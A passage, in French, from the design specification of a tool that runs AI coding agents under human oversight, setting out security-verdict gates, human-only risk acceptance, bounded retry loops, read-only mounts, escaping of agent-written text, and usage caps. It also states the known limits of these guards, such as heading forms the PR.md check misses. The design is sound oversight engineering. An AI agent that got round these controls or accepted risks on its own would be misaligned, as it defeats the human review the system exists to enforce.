  une), tant qu'un survivant de la campagne porte une proposition ni ratifiée
  ni refusée — celle du codeur comme celle de `nunki` — en nommant chacune et
  les deux commandes, et quand une issue lue dans le fichier du codeur est
  refusée. Il cherche chaque test nommé **dans l'arbre du commit qu'il
  pousse** ; la porte 7 le cherche dans l'arbre de travail qu'elle vient de
  trouver propre. Une proposition ne bloque donc jamais la mission, elle
  bloque le push : c'est là que le HQ répond.
- **Rien ne se pousse en rouge.** Il n'existe pas de drapeau pour passer
  outre. Un constat de sécurité ne se ferme que corrigé, ou démontré faux
  positif en une phrase que le HQ contre-vérifie, ou **accepté comme risque
  par l'humain**. L'acceptation passe par un verbe,
  `nunki mission accept <mission> --because <pourquoi>`, qui l'écrit dans l'état
  de `nunki` et, daté, dans le `FOLLOWUP_HQ.md` ; `VERDICT.json` reste
  `FINDINGS` — c'est l'état qui sait que l'humain a levé le constat, et
  `nunki push` le lit là. Aucun agent n'accepte un risque.

  **La levée par `nunki` des seuls `LOW` et `INFO`.** `VERDICT.json` porte,
  en plus du rapport, une liste `findings` où chaque constat a une sévérité
  (`HIGH`, `MEDIUM`, `LOW`, `INFO`, selon ce qu'il permet à un attaquant)
  et, pour `LOW` et `INFO`, une phrase `why_acceptable`. Quand l'agent
  sécurité conclut `FINDINGS` et que **tous** les constats sont `LOW` ou
  `INFO`, liste non vide, `nunki` lève lui-même le verdict entier : une
  acceptation inscrite dans l'état comme celle de `mission accept`, marquée
  comme celle de `nunki` et non d'une personne, sa raison étant la liste des
  constats et de leurs `why_acceptable`, puis la même transition. Ce n'est
  pas un agent qui accepte : c'est une règle de `nunki`, sur le classement de
  l'agent, et elle est décidée sur le verdict lu une seule fois. Fermé par
  défaut : sans liste, liste vide, liste illisible, sévérité inconnue,
  constat sans titre visible, `LOW`/`INFO` sans raison visible, un seul
  `MEDIUM` ou `HIGH`, ou un `CLEAR` qui porte des constats : arrêt à
  `Findings`, ou verdict refusé, comme avant. La levée par `nunki` obéit à
  toutes les règles de `push` sur la levée humaine ; `FOLLOWUP_HQ.md` la
  consigne avec les constats, `mission status` la liste, `push` l'affiche
  sous « accepted by nunki (LOW/INFO) ».

  **Deux formes, et deux verbes**, pour nommer par quoi passe le geste du
  HQ :

  - `nunki mission accept <mission> --finding <nom> --because <pourquoi>`
    **inventorie** un constat levé et ne conclut rien : itérer sur la liste
    n'est pas la clore, et une session qui prendrait la première acceptation
    pour la dernière pousserait sur un rapport que personne n'a fini de lire.
    Sans `--finding`, c'est ce que le rapport porte encore qui est levé, et
    la mission conclut.
  - `nunki mission accept <mission> --fixed-by <commit> --because <comment
    le HQ l'a vérifié>` lève le rapport entier **comme corrigé**, et non
    comme un risque accepté : le codeur l'a corrigé après le dernier tour,
    l'agent sécurité n'a pas attaqué la correction, et le HQ l'a vérifiée.
    Mesuré (#162) : sur une mission `critical`, le troisième tour rapporte
    un `MEDIUM`, le codeur le corrige, et la seule levée possible était
    l'acceptation d'un risque — la pull request disait « accepted, not
    fixed » d'un constat corrigé, et le HQ a dû y ajouter un paragraphe à
    lui. Seulement une fois les tours épuisés : tant qu'il en reste un, il
    attaque la correction, et c'est le chemin d'`iterate`. Le commit doit
    venir après celui que le dernier tour a attaqué et être sur la branche
    poussée. Il n'est lu qu'en hexadécimal, si bien que rien de ce qui est
    passé là ne peut se lire comme une option de git, et il est inscrit par
    son identifiant complet. Le HQ l'apprend où il lit quoi faire :
    `mission wait`, `verify` et le `FOLLOWUP_HQ.md` du plafond des tours le
    nomment à côté d'`accept` dès que les tours sont épuisés. Si plusieurs
    levées suivent le dernier rapport, la plus récente décide entre corrigé
    et accepté.
  - `nunki mission iterate <mission>` renvoie au codeur en volet. C'est un
    **geste**, pas un défaut : un `verify` qui renverrait de lui-même
    dépenserait un volet que l'humain voulait peut-être dépenser en
    acceptation. Sur un `FINDINGS`, `--because` est facultatif : donné, il
    est écrit daté dans `FOLLOWUP_HQ.md` et joint à la cause du volet.
    Mesuré (#182) : il était accepté puis perdu, et le codeur repartait sans
    la décision du HQ, qui étendait la correction à une seconde fonction que
    le rapport ne nommait pas.
  - **Et une mission vérifiée se relit avant de se pousser.** Le HQ relit le
    code (2) ; ce qu'il refuse repart au codeur par le même verbe,
    `nunki mission iterate <mission> --because <ce qui est refusé>`, depuis
    `Verified`. La raison est **obligatoire** : c'est ce que le codeur lit,
    écrite dans `FOLLOWUP_HQ.md`, et la cause du volet. C'est un volet comme
    les autres, compté dans la même borne ; sans volet restant, la mission
    est rendue à l'humain et `retry` rend la borne. Sans ce geste, une
    branche vérifiée qui porte un commit hors de son sujet — un contournement
    d'un défaut de l'outillage, par exemple — ne peut que partir telle quelle
    ou être abandonnée.
  - **Aux portes, sur une campagne incomplète** (arrêtée à son délai ou
    annulée, 4.4), `iterate --because` est accepté aussi, et à la
    contre-épreuve : il ouvre un volet comme une
    porte 7 rouge, avec la raison dans `FOLLOWUP_HQ.md`. Ce n'est pas une
    revue : le niveau d'exigence ne le borne pas, et `--override` y est
    refusé, faute de rien à outrepasser.
  - `--because` n'est jamais facultatif : un risque accepté sans raison n'est
    pas accepté, il est oublié.
  - **Une acceptation vaut pour un `HEAD`**, comme le verdict qu'elle lève.
    Un nouveau commit la périme au lieu de la reporter en silence. Seule
    exception : une fois les tours de sécurité épuisés, la levée du dernier
    verdict vaut pour les commits venus après lui (ci-dessous).
- **Les tours de sécurité sont bornés par le niveau d'exigence.** Un tour
  est un verdict que l'agent sécurité conclut (`CLEAR` ou `FINDINGS`) :
  aucun au niveau `prototype`, un au niveau `standard`, trois au niveau
  `critical`. Quand les portes passent et que la sécurité viendrait ensuite,
  tours épuisés, l'agent n'est pas lancé. Si le dernier verdict conclu est
  `CLEAR`, la mission passe `Verified`. S'il est `FINDINGS`, elle revient à
  `Findings` avec ce dernier rapport : **la borne ne vérifie jamais seule**,
  `Verified` reste atteint par un `CLEAR` ou par une levée humaine
  (`accept`), et un `iterate` ouvre un volet borné comme les autres.
  `FOLLOWUP_HQ.md` consigne la borne atteinte (`n / max`) et que la
  correction venue après le dernier tour n'a pas été attaquée.
  - **`push`, tours épuisés.** Aucun verdict ne peut plus venir sur un
    commit ultérieur : le dernier verdict conclu vaut donc pour les commits
    venus après lui sur la branche — un `CLEAR` tel quel, un `FINDINGS`
    seulement si un humain a levé le verdict entier **après** sa conclusion,
    sur son commit ou un commit ultérieur de la branche. Un verdict sur un
    commit que la branche ne contient pas est refusé. `push` et
    `FOLLOWUP_HQ.md` nomment ces commits « non attaqués par l'agent
    sécurité ». Tant qu'un tour reste, la règle du `HEAD` est inchangée.
  - **Une levée tient.** `accept` efface le rapport retenu : après une
    levée, une revue du HQ dont le volet passe les portes à la borne est
    vérifiée, et le rapport levé ne revient pas.
  - **Un `prototype`** ne joue aucun tour, et `push` ne lui demande aucun
    verdict de sécurité, comme pour `security: gates`.
- **La boucle est bornée, et la borne est un paramètre** : **trois volets**
  par défaut. Au troisième retour au codeur
  sur une même mission, le HQ ne relance pas : il s'arrête et remonte à
  l'humain, avec les trois constats côte à côte. La valeur se règle dans
  `nunki.yaml` et par mission (`MISSION.md` prime), jamais en dur dans le
  moteur ; la mettre à zéro n'est pas « sans limite » mais « aucune
  itération : le premier rouge remonte ». **La borne vaut pour toute la vie
  de la mission** : les volets se comptent par la longueur de leurs causes
  enregistrées, jamais par un compteur qu'un verbe remet à zéro, et la
  dépasser est une décision du HQ, un volet par `retry`, écrite. Un renvoi
  du HQ après revue (`iterate --because` depuis `Verified`) est un volet
  comme un autre ; au niveau `standard`, un second demande `--override`.
- **Le niveau d'exigence lie aussi le HQ.** `nunki mission iterate` sur un
  `FINDINGS` est refusé quand le niveau dit que le rapport ne bloque pas :
  à `standard`, un rapport sans `HIGH` ; à `critical`, à partir du deuxième
  tour, un rapport sans `HIGH`. Un rapport dont les constats ne portent pas
  de sévérité lisible bloque, comme avant. Le refus nomme les deux voies :
  `mission accept --because`, ou `mission iterate --override --because
  <pourquoi>`, écrit daté dans `FOLLOWUP_HQ.md` comme un écart au niveau
  d'exigence ; `--override` là où rien n'est refusé est refusé.
  `mission status` liste chaque écart avec sa raison, `nunki push` les
  ajoute au corps de la pull request (« Departures from the rigor ») sans
  toucher `PR.md`, et la ligne de `mission wait` sur un rapport qui ne
  bloque pas le dit et nomme `accept` d'abord. La règle d'arrêt des tours
  ne tient plus à la discipline du HQ : l'outil la tient.
- **Un constat accepté n'est pas un constat corrigé, et la pull request est
  publiée.** Quand le verdict de sécurité sur lequel `nunki push` s'appuie
  est un `FINDINGS` levé — par `mission accept`, ou par `nunki` pour des
  `LOW`/`INFO` —, ses constats ne sont pas corrigés, et le rapport de
  l'agent sécurité les décrirait sur la forge, où une modification
  ultérieure laisse l'original dans l'historique.
  - **L'agent sécurité n'écrit pas dans `PR.md`.** Son profil ne monte pas
    le fichier en écriture : il le lit par le montage en lecture seule du
    dossier, comme `MISSION.md`, et ne peut ni l'écrire, ni le remplacer, ni
    le retirer. Son rapport, dans `VERDICT.json`, est tout son livrable.
    C'est là la garde : rien de ce que `nunki push` retient ne dépend d'une
    lecture du Markdown. Mesuré sur un moteur réel, y compris au changement
    de rôle sur un même projet Compose : le conteneur de l'agent sécurité
    est un autre que celui du codeur ou de l'intégrateur, et `PR.md` n'y
    est pas en écriture.
  - **`nunki push` écrit la section Security de la pull request.** Le corps
    envoyé est le texte de `PR.md`, inchangé, puis la note sur les écarts,
    puis une section sous le titre `## Security`, écrite par `nunki` à
    partir du verdict de sécurité sur lequel le push s'appuie :
    - sans agent sécurité (ou un `prototype`, qui ne joue aucun tour),
      aucune section ;
    - sur un `CLEAR`, le commit attaqué, puis le rapport tel que l'agent l'a
      écrit ;
    - sur un `FINDINGS` levé, retenu, la note : combien de constats par
      sévérité, acceptés par qui (le HQ, ou `nunki` pour des `LOW`/`INFO`),
      et que leur détail est retenu jusqu'à leur correction — aucun mot du
      rapport, d'un titre de constat ni d'un `why_acceptable`, ni dans le
      titre ni dans le corps ;
    - sur un `FINDINGS` levé comme corrigé (`--fixed-by`), retenu : combien
      de constats par sévérité, le commit qui les a corrigés, que l'agent
      sécurité ne l'a pas attaqué et qui l'a vérifié — mais ni la raison du
      HQ, qui peut décrire le constat autant que la correction, ni la
      promesse de publier « une fois corrigé » : une correction que l'agent
      n'a pas attaquée n'ouvre pas le rapport ;
    - sur un `FINDINGS` levé comme corrigé, publié : le commit, qui l'a
      vérifié et comment, puis les constats et le rapport ;
    - sur un `FINDINGS` levé, publié, qui l'a accepté, chaque constat avec
      sa sévérité, son titre et sa raison, puis le rapport.

    Quand les tours sont épuisés, la section nomme aussi les commits que
    l'agent sécurité n'a pas attaqués. Le rapport est cité ligne à ligne
    (`> `), après que chaque caractère de contrôle a été rendu visible : un
    `\r` seul, que la forge lit comme un saut de ligne, ne peut pas faire
    sortir une ligne de la citation. La section vient en dernier, après la
    note sur les écarts : rien de ce que `nunki` écrit ne suit la prose de
    l'agent. `PR.md` lui-même n'est pas touché.
  - **Le rapport et les constats viennent de l'état de `nunki`**, gardés
    avec le verdict quand `verify` le conclut, depuis la lecture même sur
    laquelle le verdict et la levée sont décidés. `nunki push` ne lit jamais
    `VERDICT.json`, que chaque rôle réécrit. Un état écrit par un `nunki`
    plus ancien n'en garde rien : la section dit alors que le nombre, les
    constats ou le rapport n'ont pas pu être lus, plutôt que de les deviner
    ou de lire le verdict d'un autre rôle.
  - **Le projet décide, dans `nunki.yaml`** : `security_findings: withhold`
    (le défaut, et ce que veut dire une clé absente) ou `publish`, pour un
    dépôt que seuls ses propriétaires lisent.
  - **Sans `PR.md`, ou vide, il n'y a pas de pull request** : la branche est
    poussée, aucune pull request n'est ouverte, et `nunki push` le dit.
  - `nunki push` dit ce qu'il a retenu, et sur combien de constats.
    `VERDICT.json` et `FOLLOWUP_HQ.md` les gardent en entier : rien n'est
    caché au HQ. Après `mission accept`, `mission status` montre l'étape et
    plus le rapport.
  - **Un seul cas de transition, grossier exprès.** Une mission dont l'agent
    sécurité a tourné sous un `nunki` plus ancien a écrit sa section dans
    `PR.md`, comme son rôle le lui disait. Un push qui doit retenir refuse
    donc, avant que rien ne parte, un `PR.md` qui porte une ligne où un `#`
    précède la première lettre et où les premières lettres sont
    `security`, sans égard à la casse (les sauts de ligne sont ceux de la
    forge : `\n`, `\r\n`, un `\r` seul). Il nomme chaque ligne et les deux
    issues : éditer `PR.md` (le HQ le peut), ou
    `security_findings: publish`. Il refuse ; il ne coupe jamais, et ne
    décide nulle part où une section finit. Ce refus n'est pas la garde (la
    garde est le montage) : il rappelle au HQ de lire `PR.md`.
  - **La limite, écrite.** Ce que le codeur ou l'intégrateur écrit dans
    `PR.md` est publié tel quel, un constat qu'ils décriraient compris :
    `nunki` ne lit pas leur prose, et le HQ lit `PR.md` avant un push. Une
    forme que le refus de transition ne voit pas (`<h2>Security</h2>`,
    `Security` souligné de `===`, un titre qui commence par un autre mot)
    relève de cette limite. Une pull request ouverte à la main l'est depuis
    `PR.md` tel qu'il est, sans la section que `nunki` aurait écrite.
- **Une décision attendue n'est pas une borne épuisée.** Un codeur qui finit
  son lot hormis des survivants qu'il ne peut ni tuer ni figer en bug le
  termine par `Lot: <lot> — awaits ruling: <quoi>`. `nunki` vérifie que
  chaque identifiant nommé est un survivant de `MUTANTS.json` sans issue (ni
  celle du HQ, ni celle du codeur) — une ligne qui n'en nomme aucun est une
  tentative échouée — puis rend la mission tout de suite,
  `AwaitingRuling { lot, what, attempt, survivors }`, sans consommer de
  tentative. Un survivant qui porte déjà une proposition valide n'est pas
  « sans issue » et ne peut pas être nommé. Le HQ tranche
  (`nunki mission mutants <id> --equivalent … --because …`) puis reprend. Depuis cette remise, `retry` reprend le même
  travail **à la tentative suivante**, sans rendre de budget, ou, si la
  tentative qui demandait était la dernière, rend la mission comme
  `LotAttemptsExhausted` : aucune tentative ne dépasse la borne, et
  `FOLLOWUP_HQ.md` dit lequel des deux.
- **Des services que personne n'a approuvés.** Là où un profil système est
  dû (intégration, agent de sécurité), un fichier de services dont le rendu
  n'est pas approuvé rend la mission à l'humain : la remise nomme le
  fichier et l'empreinte du commit d'où part la branche, ne consomme aucune
  tentative, et `retry` reprend le même rôle à la même tentative ; ses verbes
  nomment la mission (`nunki services --show <mission>`, `--approve
  <empreinte> <mission>`), pour que l'approbation lise là où le profil lit.
  `nunki check --mission` en fait une ligne rouge. `mission
  start` pose déjà la question (4.2, règle 1), et aucune modification d'un
  agent n'est levée : cette remise ne reste que pour un rendu que le
  lancement n'a pas vu sans approbation — une approbation retirée depuis, ou
  une mission lancée avant que la question y soit posée.
- **Et la main rendue se reprend.** Hors décision attendue, les façons
  d'atteindre « rendue à l'humain » sont une borne qui s'épuise — les
  tentatives d'un lot, celles d'un rôle, les volets. `resume` lève une suspension, `iterate` et `accept`
  ne partent que de `FINDINGS`, et le moniteur abandonne l'étape : sans verbe
  pour en sortir, une mission qui a épuisé ses volets serait finie sans être
  terminée.
  `nunki mission retry <mission> --because <ce qui a changé>` la reprend, sur
  le travail où elle s'est arrêtée. Il rend entières les tentatives d'un lot
  ou d'un rôle — remettre ce compteur *est* le verbe, pas un effet de bord :
  sans cela le rouge suivant retombe dans la même remontée. Les volets, non :
  après `VoletsExhausted`, `retry` en accorde **un**, écrit daté dans
  `FOLLOWUP_HQ.md` (« Volet 4 of 3, granted by the HQ: <pourquoi> »), et le
  rouge suivant rend de nouveau la mission. Un `retry` depuis une autre
  remise ne touche pas au compte. `mission status` affiche `volets n / cap`
  et, au-delà, `(m granted by the HQ)` ; la ligne de `mission wait` sur
  `VoletsExhausted` nomme le compte et le verbe. Mesuré avant ce changement :
  10 missions sur 50 dépassaient trois volets, l'une en comptait douze. La raison n'est pas facultative et ne
  va pas que dans l'état : elle est écrite dans `FOLLOWUP_HQ.md`, que chaque
  rôle lit avant tout le reste, parce que ni l'arbre ni la cause n'ont bougé
  d'eux-mêmes — un `retry` qui ne dit rien rachète la même remontée. Une
  mission que l'humain a **appelée off** avec `end` n'est pas une borne
  épuisée : elle est refusée, sinon `end` deviendrait un verbe sur lequel il
  ne peut pas compter.
- **Savoir quand la mission s'arrête.** `nunki mission wait <mission>` bloque
  jusqu'à un arrêt sur lequel quelqu'un doit agir, puis écrit une ligne,
  `<id> · <étape> · <détail> · awaits <qui>: <quoi>`, et sort avec un code
  par sorte d'arrêt : 0 vérifiée (ou déjà poussée, ou archivée), 10
  `FINDINGS`, 11 rendue à l'humain (une décision attendue comprise), 12
  suspendue ou fenêtre du compte épuisée, 13 moniteur arrêté sur une erreur
  ou porte injouable, 14 aucun moniteur alors que l'étape n'est pas un
  arrêt et qu'aucune campagne de la mission ne tourne, 15 délai `--timeout`
  atteint. Sans moniteur, une campagne lancée en arrière-plan fait encore
  avancer la mission : `wait` attend tant que l'enregistrement du slot dit
  qu'elle tourne, que son journal n'a pas sa dernière ligne et que son
  délai n'est pas passé, puis sort en 14 en disant qu'elle est finie et que
  `nunki verify` la relit (#183). Une campagne morte avant sa dernière
  ligne le fait attendre jusqu'à son délai : l'enregistrement ne la
  distingue pas sans interroger le conteneur. **Les verbes qui lancent ou trouvent
  le moniteur la nomment** sous sa ligne — `mission start`, `verify`,
  `mission resume`, `mission retry` : c'est là, au moment où il agit, que le
  HQ apprend qu'il peut être prévenu de l'arrêt au lieu de sonder
  `mission status`, quel que soit son harnais (4.3). Elle **lit** et ne conduit jamais :
  aucun verrou, aucun lancement (ouvrir l'état peut créer ses répertoires
  manquants). Le moniteur termine son journal sur la même ligne, construite
  par la même fonction, et son journal n'écrit que ce qui change. L'état
  porte une révision, avancée à chaque écriture ; le moniteur consigne
  pourquoi il s'arrête avec la révision de l'état sur lequel il s'arrête, et
  `wait`, qui lit le moniteur avant l'état, ne tient ce mot pour actuel que
  sur cette révision. Tout texte écrit par un agent ou un auteur de commit
  est affiché échappé : caractères de contrôle, bidirectionnels et
  invisibles rendus visibles, jamais bruts.
- **Un run tombé pour une cause du harnais ne compte pas.** Quota atteint,
  jeton expiré, réseau, plantage : `nunki` attend et rejoue le run, sans
  consommer une tentative ni un volet, ni écrire un verdict, avec l'attente
  croissante et le plafond de 4.3. Seul un run fini, ou échoué pour une cause
  de la mission (blocage constaté, contrat non rempli), avance la machine à
  états.

## 5. Pris à l'existant, construit ici

Vérifié sur les pages des projets et la documentation officielle.

| besoin | candidat existant | verdict |
|---|---|---|
| règles lues par tout harnais | `AGENTS.md` (standard de fait ; Claude Code le lit seul, ou par import `@AGENTS.md` ou lien derrière un `CLAUDE.md`, documenté) | **pris** |
| outils exposés à tout harnais | MCP | **pris** pour ce qui doit être appelé par l'agent |
| compétences réutilisables | `SKILL.md`, standard ouvert (agentskills.io), adopté par OpenCode, Codex, Gemini CLI, Cursor, Copilot, Goose, Roo, Kiro, Amp | **pris** |
| slots isolés par agent, multi-harnais | Vibe Kanban (en fin de vie), claude-squad (déprécié en février 2026), Conductor (Mac seulement), Container Use (Dagger, vivant) | **construit ici** : aucun ne garantit l'`origin` inatteignable, deux sont morts, et c'est trois appels |
| bac à sable | conteneurs OCI par Compose généré ; devcontainer réduit à une vue IDE ; micro-VM (bacs à sable Docker pour agents, `container` d'Apple : macOS 26 et Apple silicon seulement) pour l'isolation du noyau | **pris** (Compose) ; micro-VM à évaluer un jour pour l'agent sécurité, jamais comme base |
| pilotage par spec, rôles d'agents | spec-kit (GitHub), méthode BMAD | à lire ; BMAD a des rôles (dev, QA…) mais ni intégrateur branché sur de l'infra réelle, ni HQ, ni portes |
| services d'intégration jetables | le fichier Compose des services du projet, fusionné dans le Compose généré par `nunki` | **pris**. Pas Testcontainers : il lève des conteneurs depuis le processus de test, donc depuis le conteneur de l'agent, donc avec le socket Docker — ce que 3.2 interdit |
| protocole de mission, contrat de run, reprise à froid | — | **construit ici** : personne ne le livre |
| portes de vérification déterministes | — | **construit ici** |
| HQ comme lieu de décision, journal en trois étages | — | **construit ici** |
| agent sécurité en boucle | outils de scan par stack (audit de dépendances, SAST, fuzzers), à orchestrer | **construit ici** pour l'orchestration, outils pris |
| la règle « refuser est sûr, demander est dangereux » | — | **construit ici**, et à écrire dans chaque adaptateur |

## 6. Ce que cette version ne dit pas encore

- Le format de la prose de `MISSION.md` et de `JOURNAL.md`, à reprendre des
  gabarits existants ; seul l'en-tête structuré est fixé (4.1).
- Le schéma exact de `nunki.yaml`, de l'en-tête de mission, de `VERDICT.json`
  (dont le champ `findings` est désormais fixé, 4.5)
  et des définitions de profil : leurs champs sont nommés ici, leur forme se
  fixe avec le premier code, et se versionne.
- L'observabilité (Langfuse ou autre), volontairement hors du socle.

## 7. Ce que ça coûte, dit une fois

Voici l'addition.

- **Un cycle complet, au pire cas** : une mission codeur, sept portes dont la
  mutation, une mission d'intégration, une mission de sécurité, puis jusqu'à
  trois fois (volet codeur, portes, intégration, sécurité). Sur un projet
  moyen, c'est une journée. La borne de trois volets et une seule campagne
  par mission, suivie de sa contre-épreuve, sont ce qui l'empêche de
  doubler.
- **La consommation** : trois rôles par mission triplent les tokens d'une
  mission solitaire, et tout est pris sur la **fenêtre de l'abonnement**
  de l'humain, partagée avec sa session HQ (4.3) : plusieurs slots en parallèle
  la saturent, et la session HQ avec. `nunki.yaml` porte un **plafond par
  mission en tokens et en runs** et un comportement en quota atteint
  (attendre, puis remonter à l'humain), parce que sans plafond une boucle
  bornée à trois volets peut encore consommer une nuit de fenêtre. Claude
  Code rend la consommation dans sa sortie structurée, en quatre sortes
  (entrée, sortie, cache écrit, cache lu — mesuré sur v2.1.266), et le trait
  la rend pour tout run fini, quelle qu'en soit l'issue : un run tombé pour
  quota a consommé aussi. `max_runs` et
  `max_tokens` sont **facultatifs et sans valeur par défaut** — les runs sont
  déjà bornés par les tentatives et les volets (pire cas légitime d'une
  mission de deux lots : 48), et un chiffre de tokens attend des missions
  réelles mesurées ; d'ici là `nunki mission status` affiche ce que chaque
  mission a dépensé, sorte par sorte. `max_tokens` compte les quatre sortes
  additionnées. Le plafond se vérifie **entre deux runs**, au site de
  lancement : un run en cours n'est jamais tué pour lui, si bien qu'une
  mission peut le dépasser d'un run au plus ; atteint, `nunki` pose sa retenue
  avec la raison, et on le relève dans l'en-tête, par `nunki mission reframe`,
  puis `nunki mission resume`. Un run se compte quand `nunki verify` le
  relit, quel que soit le rôle — le premier run du codeur compris, lancé par
  `nunki mission start`.
  **Le temps de travail a sa borne aussi** : `max_work_hours`, facultatif et
  sans valeur par défaut comme les deux autres, compte les heures de travail
  de l'outil, pas l'horloge. Mesuré sur sept missions d'un même projet,
  l'attente humaine faisait 42 % de l'horloge : une borne qui la compterait
  tomberait pour des nuits et des week-ends. Elle compte la durée de chaque
  run telle que le harnais la rend — le `duration_ms` de Claude Code, présent
  sur 660 des 662 runs archivés d'un projet — et celle des campagnes de
  mutation, de leur lancement à la dernière écriture de leur journal, tenue
  à côté d'elles dans `MUTANTS.time.jsonl`, parce qu'une campagne est relue
  par le premier verbe qui la regarde. Elle se vérifie au même site que les
  deux autres : une mission peut la dépasser du run en cours et des campagnes
  lancées avant le run suivant. Atteinte, la retenue dit ce qui reste — les
  lots pas faits, les volets dépensés, les survivants sans issue — et se
  relève de la même façon. Un run dont le harnais ne rend pas de durée, ou
  une campagne qu'aucune relecture n'a chronométrée — encore en cours, ou
  emportée avec son conteneur par un changement de profil —, n'est jamais
  compté zéro : `nunki mission status` le compte à part, et les runs qu'un
  `nunki` plus ancien a relus s'y lisent comme non chronométrés. Deux
  limites écrites : les campagnes d'avant cette borne n'ont laissé aucune
  ligne et ne sont pas comptées ; et on n'a pas mesuré si un run gelé par
  `nunki mission pause` continue de compter dans le `duration_ms` du
  harnais. La valeur se fixe par mission, à partir
  d'une estimation — le nombre de lots fois la durée mesurée d'un lot, plus
  une campagne et un tour de sécurité — et un défaut attend des missions
  mesurées.
- **Les tests système sur une vraie API tierce** : lents, instables, à effets
  de bord, et deux missions parallèles partagent le même palier de test et se
  marchent dessus. Une mission d'intégration qui déclare un fournisseur réel
  **verrouille ce fournisseur** pour les autres missions du projet le temps
  de ses runs — un verrou de plus dans l'état de `nunki` (4.2), à côté du verrou
  de slot. Un fournisseur réel est un service que l'en-tête déclare
  `shared: true`, posé par l'humain au cadrage : rien n'est deviné des
  domaines. Le verrou se déduit de
  l'état : un fournisseur est pris tant qu'une autre mission se tient à son
  étape d'intégration avec un run enregistré et le déclare. Relu, le run est
  oublié et le verrou tombe avec lui, si bien qu'aucune mission finie,
  recadrée ou tombée ne laisse de verrou derrière elle. Un verrou court, un
  fichier par fournisseur, n'encadre que la vérification et le lancement,
  pour que deux moniteurs ne trouvent pas ensemble un fournisseur libre. Un
  intégrateur dont un fournisseur est pris n'est pas lancé : `nunki verify` le
  dit (`busy`), sans tentative consommée, et le moniteur de la mission
  regarde à nouveau chaque minute.
- **La connexion sans interface** : un geste humain avec navigateur par
  harnais et par an pour Claude Code, un jeton partagé par tous les slots,
  dont la révocation arrête tout d'un coup.
- **Ce que `nunki check` ne voit pas** : la protection de branche côté forge
  sans le jeton du projet — et la ligne du jeton est alors rouge — ou déclarée
  `by_hand`, et ce que l'agent lit dans son propre conteneur. Il le dit
  au lieu de se taire.
